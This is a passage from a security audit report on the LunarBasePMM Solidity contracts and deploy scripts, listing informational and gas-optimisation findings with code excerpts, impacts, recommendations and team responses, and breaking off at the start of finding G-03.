- `initialize()` (L17-L25): default block delay, its event and the initial pause (L21-L24)

## Impact

No impact today. Duplicated initialisation logic and magic numbers make it easy for the proxy's initial state to drift from the implementation's.

## Recommendation

Define a named constant for the default block delay and move the shared tail into one internal function (for example, `_initCoreDefaults()`) called from both the constructor and `initialize()`.

## Team Response

Acknowledged.

# [I-05] The `deployPoolImplementation` Config Flag Is Never Checked

## Severity

Informational Risk

## Description

The deploy config carries a `deployPoolImplementation` flag. It is read with a default, and the scripts write it back, but no script ever branches on it:

```solidity
// script/utils/PoolUUPSConfig.sol:41
cfg.deployPoolImplementation = json.readBoolOr(".deployPoolImplementation", cfg.implementation == address(0));
```

`DeployPoolUUPSImplementation` always deploys a new implementation, whatever the flag says:

```solidity
// script/DeployPoolUUPSImplementation.s.sol:19-25
function run() external returns (address implementation) {
    PoolUUPSDeployConfig memory cfg = _readPoolUUPSDeployConfig();
    _validateImplementationDeployConfig(cfg);

    vm.startBroadcast();
    implementation = address(new PoolUUPS(cfg.x, cfg.y, cfg.implementationOwner, cfg.operators));
    vm.stopBroadcast();
```

The other uses only reset it to `false` after a run (`DeployPoolUUPSImplementation.s.sol:42`, `DeployPoolUUPSProxy.s.sol:42`, `MinePoolUUPSProxyCreate2.s.sol:39`) and serialise it (`PoolUUPSConfig.sol:110`).

An operator who sets `deployPoolImplementation: false` to reuse an existing implementation still gets a new one deployed, and the script rewrites the config's `implementation` field with the new address (`DeployPoolUUPSImplementation.s.sol:40-41`).

## Location of Affected Code

File: [script/utils/PoolUUPSConfig.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/utils/PoolUUPSConfig.sol)

- `_readPoolUUPSDeployConfig()` (L36-L56): `cfg.deployPoolImplementation = json.readBoolOr(".deployPoolImplementation", cfg.implementation == address(0));` (L41)
- `_writePoolUUPSDeployConfig()` (L104-L127): `json = key.serialize("deployPoolImplementation", cfg.deployPoolImplementation);` (L110)

File: [script/DeployPoolUUPSImplementation.s.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/DeployPoolUUPSImplementation.s.sol)

- `run()` (L19-L59): unconditional implementation deployment (L19-L25)

## Impact

Owner-run tooling only. A setting that looks like a control has no effect, which can lead to an unintended implementation deployment.

## Recommendation

Either make `DeployPoolUUPSImplementation` skip the deployment (and keep `cfg.implementation`) when the flag is `false`, or remove the flag from the config and the writer.

## Team Response

Fixed.

# [I-06] CREATE2 Salt Miner Allocates Memory on Every Attempt, so the Attempt Cap Is Unreachable

## Severity

Informational Risk

## Description

The salt-mining loop computes a candidate address on every iteration:

```solidity
// script/utils/Create2SaltMiner.sol:46-48
for (uint256 attempt; attempt < cfg.maxAttempts;) {
    salt = bytes32(cfg.saltSeed + attempt);
    predicted = _computeCreate2Address(salt, cfg.initCodeHash, cfg.deployer);
```

`_computeCreate2Address()` builds its hash input with `abi.encodePacked()`, which allocates a new memory buffer on each call:

```solidity
// script/utils/Create2AddressResolver.sol:13-15
function _computeCreate2Address(bytes32 salt, bytes32 initCodeHash, address deployer) internal pure returns (address) {
    return address(uint160(uint256(keccak256(abi.encodePacked(bytes1(0xff), deployer, salt, initCodeHash)))));
}
```

Solidity never frees memory within a call, so the free-memory pointer only moves forward. The loop runs inside one script call with gas metering paused (`:44`), and the default cap is 500,000,000 attempts:

```solidity
// script/utils/Create2SaltMiner.sol:37
cfg.maxAttempts = vm.envOr("POOL_MAX_ATTEMPTS", uint256(500_000_000));
```

Each attempt allocates at least 117 bytes (a 32-byte length word plus 85 bytes of packed data), and that memory is never freed. The delivered `foundry.toml` sets no `memory_limit`, so Foundry's default applies: `forge config` reports `memory_limit = 134217728` (128 MiB). A search therefore stops on the EVM memory limit after at most about 1.1 million attempts, several hundred times fewer than the 500,000,000-attempt cap. If the limit is raised, the run instead keeps growing host memory.

## Location of Affected Code

File: [script/utils/Create2SaltMiner.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/utils/Create2SaltMiner.sol)

- `_buildCreate2MiningConfig()` (L23-L41): `cfg.maxAttempts = vm.envOr("POOL_MAX_ATTEMPTS", uint256(500_000_000));` (L37)
- `_mineCreate2Salt()` (L43-L66): salt-mining loop (L44-L48)

File: [script/utils/Create2AddressResolver.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/utils/Create2AddressResolver.sol)

- `_computeCreate2Address()` (L13-L15)

## Impact

Off-chain tooling only. A search that needs more attempts than the memory limit allows (for example, a longer address prefix or suffix) fails with a memory error instead of finishing or reporting that the cap was reached. The configured cap is unreachable in practice.

## Recommendation

Compute the hash in scratch space with inline assembly, or save the free-memory pointer before the loop and restore it on each iteration.

## Team Response

Acknowledged.

# [I-07] Fund Script Ignores the Config's `manager` Key and Never Checks Who Is Broadcasting

## Severity

Informational Risk

## Description

The deploy tooling writes a `manager` key into each chain's `fund.pool.reserves.json`:

```solidity
// script/utils/PoolConfigWriter.sol:86-87
string memory json = key.serialize("pool", pool);
json = key.serialize("manager", manager);
```

Both callers pass the pool address as `manager` (`PoolConfigWriter.sol:41`, `PoolUUPSConfig.sol:131`). `FundCurvePMMReserves._readConfig()` never reads the key (`script/FundCurvePMMReserves.s.sol:127-139`), so it serves no purpose.

The fund script also depends on the broadcaster holding two roles, without checking either up front:

```solidity
// script/FundCurvePMMReserves.s.sol:40-49
vm.startBroadcast();
(, address broadcaster,) = vm.readCallers();

_prepareTokens(cfg, broadcaster);

pool.setLpConfig(cfg.lp, cfg.lp, cfg.lp, cfg.lp, cfg.lpPnlShareBps, 0, 0);
pool.requestDeposit{ value: _nativeValue(cfg) }(
    DepositLiquidityParams({ lp: cfg.lp, amountX: cfg.amountX, amountY: cfg.amountY, minUsedX: 0, minUsedY: 0, deadline: type(uint40).max })
);
```

`setLpConfig()` is owner-only, and `requestDeposit()` requires the caller to be the configured depositor, which is `cfg.lp` here. `_validate()` checks neither (`:57-68`), so a wrong key or a wrong `lp` surfaces as a revert from the pool rather than a clear message from the script.

## Location of Affected Code

File: [script/utils/PoolConfigWriter.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/utils/PoolConfigWriter.sol)

- `_writeFundConfig()` (L80-L96)

File: [script/FundCurvePMMReserves.s.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/FundCurvePMMReserves.s.sol)

- `run()` (L33-L55)
- `_validate()` (L57-L68)
- `_readConfig()` (L127-L139)

## Impact

Owner-run tooling only. A dead config key, and an unhelpful failure when the broadcaster is not both the pool owner and the `lp`.

## Recommendation

Remove the `manager` key from the writer, or read it and use it. In `_validate()`, require `pool.owner() == broadcaster` and `cfg.lp == broadcaster` (or document that the script must be run by the owner acting as the LP).

## Team Response

Acknowledged.

# [I-08] A `setLpConfig` Call That Changes Nothing Still Bumps the Config Nonce and Splits the LP's Next Deposit Into a New Position

## Severity

Informational Risk

## Description

`setLpConfig()` increments the LP's config nonce on every call. It does not compare the new values with the stored ones:

```solidity
// src/libraries/PositionManagerLib.sol:86-90
IPositionManager.LpConfig storage cfg = positions.lpStates[lp].config;
cfg.params = IPositionManager.LpConfigParams(depositor, yieldRate, penaltyBps, lockDuration);
cfg.feeRecipient = feeRecipient;
cfg.nonce++;
cfg.operator = operator;
```

A deposit joins the LP's active position only when that position's stored nonce equals the current one:

```solidity
// src/libraries/PositionLib.sol:80-81
reusedActivePosition = activePos != 0 && active.core.operator != address(0) && !active.core.withdrawalPending
    && active.core.principalWealth > 0 && active.config.configNonce == currentNonce;
```

So when the owner calls `setLpConfig()` with the same values the LP already has, nothing about the LP's terms changes, but the nonce moves. The LP's next deposit no longer matches its active position and opens a second one with identical terms.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `setLpConfig()` (L66-L93): config write and nonce increment (L86-L90)

File: [src/libraries/PositionLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionLib.sol)

- `resolveOrCreatePosition()` (L67-L89): active-position reuse check (L76-L88)

## Impact

A no-op config call fragments an LP's principal across positions. Each position is requested, executed and claimed separately, so the LP and the owner carry extra operations for no change in terms. No funds are at risk.

## Recommendation

Return early, or skip the nonce increment, when every field equals the stored value. If the nonce is meant to move on every call, document it.

## Team Response

Acknowledged.

# [I-09] `LpConfigUpdated` Does Not Carry the Config Nonce, so Positions Cannot Be Matched to a Config Version From Events

## Severity

Informational Risk

## Description

Each position stores the config nonce it was created under (`PositionConfig.configNonce`), and that nonce decides whether a later deposit joins the position. The event emitted when a config changes does not include it:

```solidity
// src/libraries/PositionManagerLib.sol:89, :92
cfg.nonce++;
...
emit IPositionManagerEvents.LpConfigUpdated(address(this), lp, depositor, feeRecipient, operator, yieldRate, penaltyBps, lockDuration);
```

```solidity
// src/interfaces/events/IPositionManagerEvents.sol:88-97
event LpConfigUpdated(
    address indexed pool,
    address indexed lp,
    address depositor,
    address feeRecipient,
    address operator,
    uint32 yieldRate,
    uint32 penaltyBps,
    uint32 lockDuration
);
```

An indexer has to count events per LP, or read storage, to learn which nonce a config update produced.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `setLpConfig()` (L66-L93): nonce increment and `LpConfigUpdated` emission (L89-L92)

File: [src/interfaces/events/IPositionManagerEvents.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/interfaces/events/IPositionManagerEvents.sol)

- `LpConfigUpdated` (L88-L97)

## Impact

Off-chain tools cannot tie a position's `configNonce` to the config update that set its terms without a storage read. No on-chain effect.

## Recommendation

Add the new nonce to `LpConfigUpdated`.

## Team Response

Acknowledged.

# [I-10] A Withdrawal Request Never Reads as `Executed` Because the Status Is Written and Then Deleted in the Same Call

## Severity

Informational Risk

## Description

`executeWithdrawal()` marks the request as executed and then finalizes it:

```solidity
// src/libraries/PositionManagerLib.sol:171-173
IPositionManager.WithdrawalRequest memory request = req;
req.status = REQUEST_EXECUTED;
_finalizeWithdrawal(core, positions, tokenX, tokenY, positionId, request);
```

Finalizing settles the position and cleans it up, which deletes the whole request:

```solidity
// src/libraries/PositionLib.sol:181
delete self.positionStates[positionId].withdrawalRequest;
```

A withdrawal always closes the position, so the cleanup always runs. After a successful `executeWithdrawal()` the request reads as `None`, never as `Executed`. For withdrawals the `Executed` value of `RequestStatus` (`src/interfaces/IPositionManager.sol:16-21`) is never observable.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `executeWithdrawal()` (L158-L174): status write followed by finalization (L167-L174)

File: [src/libraries/PositionLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionLib.sol)

- `_cleanupPosition()` (L165-L185)

## Impact

A reader of `getWithdrawalRequest()` cannot tell an executed withdrawal from one that never existed. The write at line 172 costs gas and has no lasting effect.

## Recommendation

Remove the status write, and document that an executed withdrawal request is cleared. If an executed marker is wanted, keep the status and clear only the other fields.

## Team Response

Fixed.

# [I-11] Two Checks on the Deposit Path Can Never Fire

## Severity

Informational Risk

## Description

`requestDeposit()` first requires the caller to be the LP's configured depositor, then calls `_validateDepositRequest()`:

```solidity
// src/libraries/PositionManagerLib.sol:104-108
IPositionManager.LpConfig storage cfg = positions.lpStates[params.lp].config;
if (msg.sender != cfg.params.depositor) revert IPositionManagerErrors.PM__NotAuthorized();
if (block.timestamp > params.deadline) revert IPositionManagerErrors.PM__DeadlineExpired();

_validateDepositRequest(positions, params.lp, params.amountX, params.amountY);
```

```solidity
// src/libraries/PositionManagerLib.sol:497-500
if (amountX == 0 && amountY == 0) revert IPositionManagerErrors.PM__ZeroAmount();
if (positions.lpStates[lp].config.params.depositor == address(0)) {
    revert IPositionManagerErrors.PM__LpNotConfigured();
}
```

1. **`PM__LpNotConfigured` is unreachable.** For an unconfigured LP the stored depositor is the zero address, and `msg.sender` is never zero, so line 105 reverts with `PM__NotAuthorized` first. The repository's own test for this case, `test_requestDeposit_revertsWhenLpNotConfigured()`, expects `PM__NotAuthorized` (`test/position-manager/PositionManager.deposit.t.sol:121-131`).
2. **The zero-amount check at execution repeats the one at request.** Amounts are written only when a request is recorded, after line 497 has rejected a request with both amounts zero. `_executeDepositCore()` copies them unchanged and checks again:

```solidity
// src/libraries/PositionManagerLib.sol:305-307
execState.usedX = execState.amountX;
execState.usedY = execState.amountY;
if (execState.usedX == 0 && execState.usedY == 0) revert IPositionManagerErrors.PM__ZeroAmount();
```

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `requestDeposit()` (L95-L113): depositor check and request validation (L104-L108)
- `_executeDepositCore()` (L285-L329): repeated zero-amount check (L305-L307)
- `_validateDepositRequest()` (L496-L509): zero-amount and `PM__LpNotConfigured` checks (L496-L500)

## Impact

Dead code and an error that callers and integrators will never see. An unconfigured LP is reported as an authorization failure, which hides the real cause.

## Recommendation

Remove the two checks. If the specific `PM__LpNotConfigured` error is wanted, test for an unconfigured LP before the caller check.

## Team Response

Fixed.

# [I-12] Three Conditions in `YieldLib` Can Only Be False at Timestamp Zero

## Severity

Informational Risk

## Description

`settleYield()` and `resumeYield()` test `block.timestamp != 0`. On a deployed chain the block timestamp is never zero, so the test is always true there:

```solidity
// src/libraries/YieldLib.sol:44-46
} else if (lastAccrual == 0 && !pos.core.withdrawalPending && block.timestamp != 0) {
    // Match the legacy zero-timestamp sentinel: accrual starts at this first settlement.
    self.annualAprWeight += uint256(pos.core.principalWealth) * pos.fee.yieldRate;
}
```

```solidity
// src/libraries/YieldLib.sol:75-78
positionState.lastYieldAccrual = uint40(block.timestamp);
if (block.timestamp != 0) {
    self.annualAprWeight += uint256(position.core.principalWealth) * position.fee.yieldRate;
}
```

`freezeYield()` tests `lastYieldAccrual != 0` immediately after `settleYield()`, which has just set that field to the current timestamp (line 49), so it too is false only when the timestamp is zero:

```solidity
// src/libraries/YieldLib.sol:61-66
settleYield(self, positionId);
PositionManagerStorage.PositionState storage positionState = self.positionStates[positionId];
IPositionManager.Position storage position = positionState.position;
if (positionState.lastYieldAccrual != 0) {
    self.annualAprWeight -= uint256(position.core.principalWealth) * position.fee.yieldRate;
}
```

The only case where `settleYield()` returns without writing is `positionId == 0` (line 30), and `requestWithdrawal()` rejects a position with no operator before it reaches `freezeYield()`.

The conditions are deliberate: they keep a zero timestamp consistent with the "never accrued" sentinel, and the repository exercises that case in `test_zeroTimestampSentinelRemainsCompatibleWithIndividualAccrual()` (`test/LazyAprAccounting.t.sol:182`) by warping the clock to zero before opening a position. That is the only way to reach the other branch.

## Location of Affected Code

File: [src/libraries/YieldLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/YieldLib.sol)

- `settleYield()` (L29-L50)
- `freezeYield()` (L60-L68)
- `resumeYield()` (L70-L79)

## Impact

The guards only matter for a clock value of zero, which exists in a test harness and on no deployed chain. In production they are constant, cost a little gas on each call, and read as if an unset accrual time were a possible state at those points.

## Recommendation

Either remove the three conditions together with the zero-timestamp test, or keep them and state in a comment that they only apply when `block.timestamp` is zero.

## Team Response

Fixed.

# [I-13] The Slot Comments on `Position` Are Wrong Because `PositionCore` Takes Two Slots

## Severity

Informational Risk

## Description

The comments on `Position` number its members as one slot each:

```solidity
// src/interfaces/IPositionManager.sol:56-61
struct Position {
    PositionCore core; // slot 0
    PositionFee fee; // slot 1
    PositionConfig config; // slot 2
    PendingFees pending; // slot 3
}
```

`PositionCore` holds an `address` (160 bits), a `uint128` and a `bool`:

```solidity
// src/interfaces/IPositionManager.sol:64-68
struct PositionCore {
    address operator; // 160 — controls the position
    uint128 principalWealth; // 128 — principal owed in normalized Y wealth units
    bool withdrawalPending; // freezes accrual while exit request is pending
}
```

160 + 128 bits do not fit in one 256-bit slot, so `operator` is in slot 0 and `principalWealth` with `withdrawalPending` in slot 1. `fee` is therefore slot 2, `config` slot 3 and `pending` slot 4. The struct takes five slots, not four.

## Location of Affected Code

File: [src/interfaces/IPositionManager.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/interfaces/IPositionManager.sol)

- `Position` (L56-L61)
- `PositionCore` (L64-L68)

## Impact

Anyone who reads position storage by slot offset from these comments (an indexer, a migration script, a storage proof) reads the wrong slot for every member after `core`. No on-chain effect.

## Recommendation

Correct the comments to the five-slot layout.

## Team Response

Fixed.

# [I-14] `DepositRequest` NatSpec Says One Slot, but the Struct Takes Three

## Severity

Informational Risk

## Description

```solidity
// src/interfaces/IPositionManager.sol:99-107
/// @notice Pending deposit request keyed by (pool, lp) (1 slot: 232/256 bits).
struct DepositRequest {
    uint112 amountX; // 112
    uint112 amountY; // 112
    uint112 minUsedX; // 112
    uint112 minUsedY; // 112
    uint40 deadline; // 40
    uint8 status; //   8
}
```

The fields total 112 x 4 + 40 + 8 = 496 bits. They pack as `amountX` with `amountY` (224 bits), `minUsedX` with `minUsedY` (224 bits), and `deadline` with `status` (48 bits): three slots. The figure 232 matches a struct with only two 112-bit amounts and an 8-bit status, so the comment appears to predate the `minUsed` and `deadline` fields.

## Location of Affected Code

File: [src/interfaces/IPositionManager.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/interfaces/IPositionManager.sol)

- `DepositRequest` (L100-L107): NatSpec comment stating one slot (L99)

## Impact

The stated footprint is a third of the real one. A reader estimating the cost of a deposit request, or reading the request by slot offset, is misled. No on-chain effect.

## Recommendation

Correct the comment to three slots (496 bits).

## Team Response

Fixed.

# [I-15] Two Unused Structs Sit Under a Misleading "1 Storage Slot Each" Heading

## Severity

Informational Risk

## Description

`IPositionManager` declares two structs that nothing in `src/` uses:

```solidity
// src/interfaces/IPositionManager.sol:23-35
// ── Pool State Sub-Structs (1 storage slot each) ────────────

/// @notice Aggregate LP liabilities + position counter.
struct PoolLiabilityState {
    uint128 totalPrincipalWealth; // 128 — aggregate LP principal owed in normalized Y wealth units
    uint32 nextPositionId; //   32 — auto-increment position counter
}

/// @notice Escrowed pending deposit amounts (1 slot: 224/256 bits).
struct PoolPendingDeposits {
    uint112 pendingDepositX; // 112
    uint112 pendingDepositY; // 112
}
```

The live storage keeps these fields directly in `PositionManagerStorage.Layout` (`src/types/PositionManagerStorage.sol`), in a different arrangement, so the structs and their heading describe a layout the contract does not have.

## Location of Affected Code

File: [src/interfaces/IPositionManager.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/interfaces/IPositionManager.sol)

- `// ── Pool State Sub-Structs (1 storage slot each)` heading (L23)
- `PoolLiabilityState` (L26-L29)
- `PoolPendingDeposits` (L32-L35)

## Impact

Dead declarations that document a storage layout which does not exist. No on-chain effect.

## Recommendation

Remove both structs and the heading.

## Team Response

Fixed.

# [I-16] The Fee Denominator Is Defined in Three Places and Also Passed as an Argument

## Severity

Informational Risk

## Description

The same constant is declared three times:

```solidity
// src/libraries/FeesLib.sol:25
uint256 internal constant BPS = 1_000_000;
// src/libraries/PeripheryLib.sol:24
uint256 internal constant BPS = 1_000_000;
// src/FeeManager.sol:18
uint256 public constant override BPS = 1_000_000;
```

`setPartnerFee()` bounds a partner fee with the `FeesLib` copy (`src/libraries/FeesLib.sol:91`), while the swap path divides by the `PeripheryLib` copy, which it passes into the split as an argument:

```solidity
// src/libraries/PeripheryLib.sol:284
(uint256 partnerFeeX, uint256 partnerFeeY,,) = fees.applySwapFeeSplit(msg.sender, feeX, feeY, BPS);
```

The bound and the divisor are equal only because the copies happen to match. Two further copies of the same value serve the yield-rate denominator and bound (`src/libraries/YieldLib.sol:15`, and `PM_BPS` at `src/libraries/PositionManagerLib.sol:28`).

## Location of Affected Code

File: [src/libraries/FeesLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/FeesLib.sol)

- `BPS` (L25)
- `setPartnerFee()` (L89-L94): `if (uint256(fee) > BPS) revert IFeeManagerErrors.FeeManager__InvalidFee();` (L91)

File: [src/libraries/PeripheryLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PeripheryLib.sol)

- `BPS` (L24)
- `_recordFees()` (L283-L289): `(uint256 partnerFeeX, uint256 partnerFeeY,,) = fees.applySwapFeeSplit(msg.sender, feeX, feeY, BPS);` (L284)

File: [src/FeeManager.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/FeeManager.sol)

- `BPS` (L18)

File: [src/libraries/FeeAccountingLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/FeeAccountingLib.sol)

- `applySwapFeeSplit()` (L46-L76): signature taking the `bps` argument (L46-L52)

## Impact

If one copy is changed, a partner fee that passes the bound could exceed the divisor used when fees are split, or the reverse. Today the three values are equal, so there is no effect.

## Recommendation

Define the denominator once, import it everywhere, and drop the `bps` argument of `applySwapFeeSplit()`.

## Team Response

Fixed.

# [I-17] The README Never Mentions the Blacklist Operator, Which Can Change Fee Policy Alongside the Owner

## Severity

Informational Risk

## Description

The README describes the fee policy as owner-managed:

```text
// README.md:121
The owner manages the origin blacklist with `setBlacklist(account, bool)`; `isBlacklisted(account)` reads membership.
```

In the code, a second role, the blacklist operator, can make the same change and three others. The owner appoints it with `setBlacklistOperator()`, and four setters accept it in place of the owner:

```solidity
// src/Pool.sol:44-48
modifier onlyBlacklistOperatorOrOwner() {
    address blacklistOperator_ = PoolAccessStorage.layout().blacklistOperator;
    if (blacklistOperator_ == address(0) || msg.sender != blacklistOperator_) _checkOwner();
    _;
}
```

`setWhitelist()`, `setBlacklist()`, `setBlacklistFeeMultiplier()` and `setMevTaxParams()` all use this modifier (`src/Pool.sol:210-230`). The delivered tests confirm the role is intended (`test_blacklistOperator_canConfigurePolicy()`, `test/Pool.whitelist.t.sol:49`), but the README never mentions it.

## Location of Affected Code

File: [README.md](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/README.md)

- Swap Flow, step 4: "The owner manages the origin blacklist with `setBlacklist(account, bool)`; `isBlacklisted(account)` reads membership." (L121)

File: [src/Pool.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/Pool.sol)

- `onlyBlacklistOperatorOrOwner` (L44-L48)
- `setBlacklistOperator()` (L206-L208)
- `setWhitelist()` (L210-L213)
- `setBlacklist()` (L215-L218)
- `setBlacklistFeeMultiplier()` (L220-L224)
- `setMevTaxParams()` (L226-L230)

## Impact

A reader of the README would conclude that only the owner can change who pays the fee multiplier, how large it is, and the MEV tax. A separate key can make all four changes. No on-chain effect.

## Recommendation

Document the blacklist operator in the README: who appoints it, the four setters it can call, and that `setBlacklistOperator(address(0))` revokes it.

## Team Response

Fixed.

# [I-18] `IPoolOracle.state` NatSpec Calls the Stored Directional Fees the Fees Charged

## Severity

Informational Risk

## Description

`IPoolOracle` is the read interface the contract describes for external pools that sync to this pool's price. Its NatSpec calls the two stored fees the fees "charged":

```solidity
// src/interfaces/IPoolOracle.sol:10-11
/// @return feeAskX24 Fee charged for Y -> X swaps in Q24 fixed-point format
/// @return feeBidX24 Fee charged for X -> Y swaps in Q24 fixed-point format
```

`state()` returns the stored directional fees (`src/Pool.sol:105-113`). A swap is charged more than that. It adds the current swap's punishment increment, then applies the sender's fee multiplier, then adds the MEV tax (`src/libraries/SwapLib.sol:29-34`, `:106-136`):

```solidity
// src/libraries/SwapLib.sol:29-30
uint24 desiredPunishmentX24 = punishmentX24(s.anchorPrice, dx, core.reserveX, core.reserveY, core.maxPunishmentX24, true);
effectiveFeeX24 = saturatingFeeX24(s.feeBidX24, desiredPunishmentX24);
```

## Location of Affected Code

File: [src/interfaces/IPoolOracle.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/interfaces/IPoolOracle.sol)

- `state()` (L13): `@return feeAskX24` and `@return feeBidX24` NatSpec (L10-L11)

## Impact

A consumer that takes the getter's fees as the fees a swap pays will underestimate the real cost of trading against the pool. No on-chain effect.

## Recommendation

Describe the two values as the stored directional fees, and note that a swap's charged fee also includes its own punishment increment, the sender's multiplier and the MEV tax.

## Team Response

Fixed.

# [G-01] Arithmetic Already Bounded by a Preceding Check Can Be `unchecked`

## Severity

Gas Optimization

## Description

Three subtractions and additions are guarded by an earlier check that rules out overflow or underflow, but still pay for Solidity's checked arithmetic.

`_applyPunishment()` returns early when the new fee is not higher, so the subtraction cannot underflow:

```solidity
// src/libraries/PeripheryLib.sol:270-272
if (effectiveFeeX24 <= storedFeeX24) return;

uint24 appliedPunishmentX24 = effectiveFeeX24 - storedFeeX24;
```

`saturatingFeeX24()` subtracts from the type maximum, then returns early when the sum would exceed it:

```solidity
// src/libraries/SwapLib.sol:99-104
function saturatingFeeX24(uint24 storedFeeX24, uint24 desiredPunishmentX24) internal pure returns (uint24 effectiveFeeX24) {
    uint24 available = type(uint24).max - storedFeeX24;
    if (desiredPunishmentX24 >= available) return type(uint24).max;

    effectiveFeeX24 = storedFeeX24 + desiredPunishmentX24;
}
```

`_previewAprNumerator()` subtracts the last update time from the current time, which can never be smaller:

```solidity
// src/libraries/YieldLib.sol:112
return self.aprNumerator + self.annualAprWeight * (block.timestamp - self.aprLastUpdate);
```

The first two run on every swap that applies punishment, the third on every APR checkpoint.

## Location of Affected Code

File: [src/libraries/PeripheryLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PeripheryLib.sol)

- `_applyPunishment()` (L266-L281): `uint24 appliedPunishmentX24 = effectiveFeeX24 - storedFeeX24;` (L272)

File: [src/libraries/SwapLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/SwapLib.sol)

- `saturatingFeeX24()` (L99-L104)
  - `uint24 available = type(uint24).max - storedFeeX24;` (L100)
  - `effectiveFeeX24 = storedFeeX24 + desiredPunishmentX24;` (L103)

File: [src/libraries/YieldLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/YieldLib.sol)

- `_previewAprNumerator()` (L110-L113): `block.timestamp - self.aprLastUpdate` subtraction (L112)

## Impact

Small gas overhead on the swap path and the yield paths.

## Recommendation

Wrap these operations in `unchecked` blocks. At `YieldLib.sol:112`, only the `block.timestamp - self.aprLastUpdate` subtraction should be unchecked; keep the multiplication and addition checked.

## Team Response

Fixed.

# [G-02] Pool Price State Is Loaded Twice per Swap and Quote

## Severity

Gas Optimization

## Description

The swap and quote path in `PeripheryLib` loads the packed `State` slot to check staleness, then calls into `SwapLib`, which loads the same slot again:

```solidity
// src/libraries/PeripheryLib.sol:186-192
PoolCoreStorage.State memory s = core.state;
if (_isStateStale(core, s.latestUpdateBlock)) revert IPoolErrors.StalePrice();

if (isXToY) {
    (amountOut,, fee, effectiveFeeX24) = core.quoteXToY(amountIn, feeMultiplier);
} else {
    (amountOut,, fee, effectiveFeeX24) = core.quoteYToX(amountIn, feeMultiplier);
}
```

```solidity
// src/libraries/SwapLib.sol:28 (quoteXToY) and :52 (quoteYToX)
PoolCoreStorage.State memory s = core.state;
```

Nothing writes the slot between the two reads.

## Location of Affected Code

File: [src/libraries/PeripheryLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PeripheryLib.sol)

- `_prepareSwap()` (L176-L195): `State` load, staleness check and quote calls (L186-L192)

File: [src/libraries/SwapLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/SwapLib.sol)

- `quoteXToY()` (L19-L36): `PoolCoreStorage.State memory s = core.state;` (L28)
- `quoteYToX()` (L43-L61): `PoolCoreStorage.State memory s = core.state;` (L52)

## Impact

One redundant warm storage read, plus its decoding, on every swap and quote.

## Recommendation

Pass the already-loaded `State` into `quoteXToY()` / `quoteYToX()`, for example via internal overloads that take `PoolCoreStorage.State memory s`, and keep the current signatures as thin wrappers for other callers.

## Team Response

Fixed.

# [G-03] The APR Aggregate Is Checkpointed Twice in One Call

## Severity

Gas Optimization

## Description

